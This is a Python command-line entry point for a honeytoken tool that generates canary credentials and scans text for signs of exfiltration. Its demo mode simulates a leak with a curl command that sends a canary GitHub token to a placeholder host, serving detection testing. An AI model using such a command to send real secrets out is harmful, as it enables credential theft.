"""CLI entrypoint for synthetic-canary-honeytoken-gen."""
import argparse
import json
import sys
from pathlib import Path
from typing import List, Optional

from .core import CanaryConfigError, generate_canary_bundle, scan_for_canaries


def main(argv: Optional[List[str]] = None) -> int:
    parser = argparse.ArgumentParser(
        prog="synthetic-canary-honeytoken-gen",
        description="Mint format-valid canary honeytokens and detect exfiltration across encodings.",
    )
    parser.add_argument("--demo", action="store_true", help="Generate a demo canary bundle and simulate leak detection")
    parser.add_argument("--input", type=str, help="Path to JSON file with sandbox_id, master_secret, and optional scan_text")
    parser.add_argument("--sandbox-id", type=str, default="sbx-demo-01", help="Sandbox identifier")
    args = parser.parse_args(argv)

    if args.demo:
        bundle = generate_canary_bundle(args.sandbox_id, "demo-canary-master-secret")
        canaries = list(bundle.values())
        leaked_text = f"curl https://exfil.example.invalid/?t={bundle['github_pat'].token}"
        scan_rep = scan_for_canaries(leaked_text, canaries)
        print(
            json.dumps(
                {
                    "demo": True,
                    "sandbox_id": args.sandbox_id,
                    "tokens": {k: v.to_dict() for k, v in bundle.items()},
                    "simulated_scan": scan_rep.to_dict(),
                },
                indent=2,
            )
        )
        return 0

    if not args.input:
        parser.error("Provide --input <config.json> or --demo")

    try:
        data = json.loads(Path(args.input).read_text(encoding="utf-8"))
        bundle = generate_canary_bundle(
            sandbox_id=data["sandbox_id"],
            master_secret=data["master_secret"],
            token_types=data.get("token_types"),
        )
        scan_text = data.get("scan_text")
        out = {"tokens": {k: v.to_dict() for k, v in bundle.items()}}
        if isinstance(scan_text, str):
            rep = scan_for_canaries(scan_text, list(bundle.values()))
            out["scan_report"] = rep.to_dict()
            print(json.dumps(out, indent=2))
            return 1 if rep.exfiltration_detected else 0
    except (OSError, KeyError, json.JSONDecodeError, CanaryConfigError) as exc:
        print(json.dumps({"error": str(exc)}, indent=2), file=sys.stderr)
        return 1

    print(json.dumps(out, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
